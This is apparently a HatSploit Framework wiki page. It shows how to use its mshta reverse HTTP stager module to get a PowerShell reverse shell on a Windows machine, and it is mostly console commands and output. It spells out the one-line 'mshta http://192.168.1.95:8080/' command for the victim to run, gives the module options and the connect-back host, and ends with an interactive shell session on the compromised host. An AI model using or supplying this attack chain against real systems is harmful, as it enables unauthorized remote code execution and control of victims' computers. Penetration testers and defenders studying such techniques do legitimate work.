HatSploit Framework has the ability to exploit Windows through one-line command entered in the command prompt (`cmd.exe`). This is a very simple method to obtain reverse shell with Windows machine, HatSploit starts http server and hosts `*.hta` file on it, after this, all we need from a target is to run `mshta http://<server>/`. After this, HatSploit will send the payload we specified in the module to the target (learn about payloads here - [[HatSploit Payloads]]).

## Practising

So, let's use `exploit/windows/stager/mshta_reverse_http` module to start server and host our `*.hta` file. Run the `show options` command to see all possible options to fill in.

```
(hsf)> use exploit/windows/stager/mshta_reverse_http
[*] Using default payload windows/generic/powershell_reverse_tcp...
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> show options
 
Module Options (exploit/windows/stager/mshta_reverse_http):
 
    Option     Value                                     Required    Description                            
    ------     -----                                     --------    -----------                            
    FOREVER    no                                        no          Start listener forever.                
    LHOST      0.0.0.0                                   yes         Local host to listen on.               
    LPORT      8888                                      yes         Local port to listen on.               
    PAYLOAD    windows/generic/powershell_reverse_tcp    yes         Payload to use.                        
    SRVHOST    0.0.0.0                                   yes         Local host to start http server on.    
    SRVPORT    8080                                      yes         Local port to start http server on.    
    URLPATH    /                                         yes         File path on server.                   
 
 
Payload Options (windows/generic/powershell_reverse_tcp):
 
    Option    Value           Required    Description           
    ------    -----           --------    -----------           
    CBHOST    192.168.1.95    yes         Connect-back host.    
    CBPORT    8888            yes         Connect-back port.

(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)>
```

Lucky, as you can see, we use `windows/generic/powershell_reverse_tcp` pre-configured by the module payload. This payload will be sent by the module to establish a PowerShell reverse tcp shell with our HatSploit, and we'll get the session opened.

Now we should just execute the `run` command to start our http server and wait for connections. For our module config, `mshta` command will look like this - `mshta http://192.168.1.95:8080/`

After this command executed, we will get the session.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> run
[*] Starting HTTP server on port 8080...
[*] Listening on port 8888...
[*] Listening for connections...
[*] Connecting to 192.168.1.65...
[*] Sending payload stage...
[*] Executing payload...
[*] Connecting to 192.168.1.65...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)>
```

Let's check that this works correctly. I'll spawn an interactive connection with the session we obtained after the payload executed.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host            Port    Latitude      Longitude    
    --    --------    ----     ----            ----    --------      ---------    
    0     windows     shell    192.168.1.65    8888    [redacted]    [redacted] 
 
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

Microsoft Windows [Version 6.1.7601]
(c) Microsoft Corporation (Microsoft Corp.), 2009. All rights reserved.

C:\Users\FELIX>whoami
whoami
felix-pb\felix

C:\Users\FELIX>
```